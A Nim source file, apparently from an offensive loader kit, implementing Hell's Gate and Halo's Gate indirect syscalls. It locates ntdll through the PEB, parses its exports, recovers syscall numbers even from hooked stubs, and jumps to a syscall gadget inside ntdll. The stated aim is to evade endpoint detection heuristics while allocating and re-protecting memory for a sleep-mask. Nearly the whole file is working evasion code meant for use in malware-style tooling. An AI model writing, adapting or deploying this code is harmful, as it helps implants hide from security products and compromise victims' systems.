## syscalls.nim — loader-owned indirect syscalls (Hell's Gate + Halo's Gate).
##
## WINDOWS-ONLY, COMPILE-VERIFIED ONLY (mingw amd64). This resolves ntdll Zw*
## system-service numbers (SSNs) at runtime and invokes them through a
## `syscall; ret` gadget that LIVES INSIDE ntdll — so the return address on the
## call stack points into ntdll, not into the loader's private image (the
## "indirect" in indirect syscalls; defeats naive "syscall from non-ntdll RIP"
## heuristics). It replaces the loader's OWN VirtualAlloc/VirtualProtect calls in
## the sleep-mask path; it does NOT touch the Go rascal, which runs as its own
## process.
##
## TECHNIQUE.
##   1. Locate ntdll via PEB->Ldr->InMemoryOrderModuleList (no GetModuleHandle).
##   2. Parse its export directory to find the target Zw* stub (no GetProcAddress).
##   3. Hell's Gate: read the SSN from the clean stub prologue
##        4C 8B D1  B8 <ssn:dword>   (mov r10,rcx ; mov eax, ssn)
##      If the prologue is hooked (a jmp/int3 was patched in), fall back to
##   4. Halo's Gate: walk neighbour stubs at ±0x20 and derive the SSN by offset.
##   5. Invoke via a naked tail-jmp stub (SysWhispers-style): globals hold the SSN
##      and the ntdll gadget; the caller's argument registers/stack pass straight
##      through untouched.
##
## HONESTY / REST-GAPS (this file is structurally faithful but NOT detonated):
##   * Compile-/symbol-verified on this build host only. The offsets, export
##     walk, and asm stub are the documented ones, but no Windows run has
##     exercised them here — treat as compile-verified until detonated, exactly
##     like winexec.sleepMask.
##   * The SSN/gadget globals are process-global, so concurrent callers would
##     race. The loader resolves + calls sequentially during single-threaded
##     startup / sleep, so this is safe in-context; a general-purpose engine
##     would need TLS. Documented, not hidden.
##   * Only the two syscalls the sleep-mask needs are wired
##     (NtAllocateVirtualMemory, NtProtectVirtualMemory). This is not a general
##     syscall surface.
##
## OPT-IN. Nothing here is reachable unless built with -d:indirectSyscalls
## (kitgen --loader-indirect-syscalls); the sleep-mask picks the classic
## VirtualProtect/VirtualAlloc path otherwise.
##
## Adapted in spirit from Hell's Gate (am0nsec/RtlMosquito), Halo's Gate
## (SEKTOR7/reenz0h) and the syscall handling in NimSyscallPacker
## (S3cur3Th1sSh1t, BSD-3-Clause). The PE walk and the AT&T naked stub below are
## our own; no winim.

when not defined(windows):
  {.error: "syscalls is windows-only — build with --os:windows".}

const NT_SUCCESS_MAX = 0x7FFFFFFF  ## STATUS >= 0 and <= this ≈ success (informational allowed)

# --- raw memory reads at fixed offsets (avoids hand-declaring full NT structs) --
template pByte(p: pointer, off: int): byte = cast[ptr byte](cast[uint](p) + uint(off))[]
template pU16(p: pointer, off: int): uint16 = cast[ptr uint16](cast[uint](p) + uint(off))[]
template pU32(p: pointer, off: int): uint32 = cast[ptr uint32](cast[uint](p) + uint(off))[]
template pPtr(p: pointer, off: int): pointer = cast[ptr pointer](cast[uint](p) + uint(off))[]

proc getPeb(): pointer =
  ## PEB is at gs:[0x60] on x64. __readgsqword is a mingw intrinsic.
  {.emit: "return (void*)__readgsqword(0x60);".}

proc utf16EqAscii(buf: pointer, lenBytes: int, want: string): bool =
  ## Case-insensitive compare of a UNICODE_STRING buffer against an ASCII literal.
  if lenBytes != want.len * 2:
    return false
  for i in 0 ..< want.len:
    var c = int(pU16(buf, i * 2))
    if c >= int('A') and c <= int('Z'): c += 32   # to-lower
    var w = int(want[i])
    if w >= int('A') and w <= int('Z'): w += 32
    if c != w:
      return false
  true

proc findNtdll(): pointer =
  ## Walk InMemoryOrderModuleList and return ntdll's DllBase (nil if not found).
  let peb = getPeb()
  let ldr = pPtr(peb, 0x18)                       # PEB.Ldr
  let head = cast[uint](ldr) + 0x20               # &InMemoryOrderModuleList
  var cur = pPtr(cast[pointer](head), 0)          # first Flink
  while cur != nil and cast[uint](cur) != head:
    let entry = cast[pointer](cast[uint](cur) - 0x10)  # LDR_DATA_TABLE_ENTRY base
    let dllBase = pPtr(entry, 0x30)
    let nameLen = int(pU16(entry, 0x58))               # BaseDllName.Length
    let nameBuf = pPtr(entry, 0x60)                     # BaseDllName.Buffer
    if dllBase != nil and nameBuf != nil and
       utf16EqAscii(nameBuf, nameLen, "ntdll.dll"):
      return dllBase
    cur = pPtr(cur, 0)                                  # Flink
  nil

proc exportDir(base: pointer): (pointer, uint32) =
  ## Return (export-directory pointer, its RVA) for a mapped module.
  let e_lfanew = int(pU32(base, 0x3C))
  let nt = cast[uint](base) + uint(e_lfanew)
  # OptionalHeader (+0x18) DataDirectory[0] (export) at +0x70 for PE32+.
  let expRva = pU32(cast[pointer](nt), 0x18 + 0x70)
  (cast[pointer](cast[uint](base) + uint(expRva)), expRva)

proc findStub(base: pointer, want: string): pointer =
  ## Resolve a Zw*/Nt* export by name → the address of its ntdll stub.
  let (ed, _) = exportDir(base)
  if ed == nil: return nil
  let nFuncs = pU32(ed, 0x14)
  let nNames = pU32(ed, 0x18)
  let funcs  = cast[uint](base) + uint(pU32(ed, 0x1C))  # AddressOfFunctions (RVAs)
  let names  = cast[uint](base) + uint(pU32(ed, 0x20))  # AddressOfNames (RVAs)
  let ords   = cast[uint](base) + uint(pU32(ed, 0x24))  # AddressOfNameOrdinals
  discard nFuncs
  for i in 0 ..< int(nNames):
    let nameRva = pU32(cast[pointer](names), i * 4)
    let namePtr = cast[cstring](cast[uint](base) + uint(nameRva))
    if $namePtr == want:
      let ordv = int(pU16(cast[pointer](ords), i * 2))
      let funcRva = pU32(cast[pointer](funcs), ordv * 4)
      return cast[pointer](cast[uint](base) + uint(funcRva))
  nil

const STUB_STRIDE = 0x20   # Zw stubs are laid out on a fixed stride

proc ssnFromClean(stub: pointer): int =
  ## Hell's Gate: a clean stub starts 4C 8B D1 B8 <ssn:dword>. -1 if hooked.
  if pByte(stub, 0) == 0x4C and pByte(stub, 1) == 0x8B and
     pByte(stub, 2) == 0xD1 and pByte(stub, 3) == 0xB8:
    return int(pU32(stub, 4))
  -1

proc resolveSSN(stub: pointer): int =
  ## Hell's Gate with Halo's Gate fallback: if the target stub is hooked, read a
  ## clean neighbour's SSN and correct by ±stride distance.
  var s = ssnFromClean(stub)
  if s >= 0:
    return s
  let baseAddr = cast[uint](stub)
  for d in 1 .. 16:
    # neighbour above: its SSN is (target + d)
    let up = cast[pointer](baseAddr + uint(d * STUB_STRIDE))
    s = ssnFromClean(up)
    if s >= 0:
      return s - d
    # neighbour below: its SSN is (target - d)
    let dn = cast[pointer](baseAddr - uint(d * STUB_STRIDE))
    s = ssnFromClean(dn)
    if s >= 0:
      return s + d
  -1

proc findGadget(stub: pointer): pointer =
  ## Find a `syscall` (0F 05) inside a known-clean stub; jumping there executes
  ## the syscall and the following `ret`, all with RIP inside ntdll.
  let baseAddr = cast[uint](stub)
  for off in 0 ..< 0x20:
    if pByte(stub, off) == 0x0F and pByte(stub, off + 1) == 0x05:
      return cast[pointer](baseAddr + uint(off))
  nil

# --- indirect invocation ------------------------------------------------------
# Process-global SSN + gadget the naked stub reads. Single-threaded use only.
var gSSN {.exportc: "rd_g_ssn".}: uint32
var gGadget {.exportc: "rd_g_gadget".}: pointer

# Naked tail-jmp stub. It moves rcx→r10 (kernel arg0), loads the resolved SSN
# into eax, and jumps to the ntdll gadget. Because it never touches rsp, the
# caller's stack arguments (arg5+) and shadow space are already in the exact
# positions the syscall ABI expects. AT&T syntax (mingw gas default).
{.emit: """
/* Return type is cosmetic: the stub tail-jmps into ntdll, so eax already holds
   the syscall's NTSTATUS on return. `long` is 32-bit on Windows (LLP64) and
   matches the int32 the Nim importc side declares — and avoids depending on
   <winternl.h> for the NTSTATUS typedef under WIN32_LEAN_AND_MEAN. */
__attribute__((naked)) long rd_do_syscall(void) {
  __asm__ __volatile__ (
    "movq %rcx, %r10\n\t"
    "movl rd_g_ssn(%rip), %eax\n\t"
    "jmp  *rd_g_gadget(%rip)\n\t"
  );
}
""".}

# Two signatures over the SAME C symbol — C is untyped at the ABI level, so both
# calls hit the identical naked stub with their own argument layout.
proc scNtAllocate(processHandle: pointer, baseAddress: ptr pointer,
                  zeroBits: uint, regionSize: ptr uint,
                  allocationType: uint32, protect: uint32): int32
  {.importc: "rd_do_syscall", cdecl.}
proc scNtProtect(processHandle: pointer, baseAddress: ptr pointer,
                 regionSize: ptr uint, newProtect: uint32,
                 oldProtect: ptr uint32): int32
  {.importc: "rd_do_syscall", cdecl.}

proc GetCurrentProcess(): pointer {.importc, stdcall, header: "<windows.h>".}

var
  ntdllBase: pointer
  ready = false

proc initSyscalls*(): bool =
  ## Resolve ntdll + a syscall gadget once. Returns false if resolution fails
  ## (caller then falls back to the classic Virtual* path).
  if ready: return true
  ntdllBase = findNtdll()
  if ntdllBase == nil: return false
  # Any clean stub yields a usable gadget; NtClose is always present + tiny.
  let anchor = findStub(ntdllBase, "NtClose")
  if anchor == nil: return false
  gGadget = findGadget(anchor)
  if gGadget == nil: return false
  ready = true
  true

proc setSSN(name: string): bool =
  let stub = findStub(ntdllBase, name)
  if stub == nil: return false
  let s = resolveSSN(stub)
  if s < 0: return false
  gSSN = uint32(s)
  true

proc ntAllocRW*(size: int): pointer =
  ## Indirect-syscall equivalent of VirtualAlloc(MEM_COMMIT|RESERVE, RW).
  if not initSyscalls() or not setSSN("NtAllocateVirtualMemory"):
    return nil
  var base: pointer = nil
  var rsize = uint(size)
  const MEM_COMMIT_RESERVE = 0x3000'u32
  const PAGE_RW = 0x04'u32
  let st = scNtAllocate(GetCurrentProcess(), addr base, 0, addr rsize,
                        MEM_COMMIT_RESERVE, PAGE_RW)
  if st < 0 or st > NT_SUCCESS_MAX: return nil
  base

proc ntProtect*(region: pointer, size: int, newProt: uint32): bool =
  ## Indirect-syscall equivalent of VirtualProtect. Returns success.
  if region == nil or size <= 0: return false
  if not initSyscalls() or not setSSN("NtProtectVirtualMemory"):
    return false
  var base = region
  var rsize = uint(size)
  var oldProt: uint32 = 0
  let st = scNtProtect(GetCurrentProcess(), addr base, addr rsize, newProt,
                       addr oldProt)
  st >= 0 and st <= NT_SUCCESS_MAX
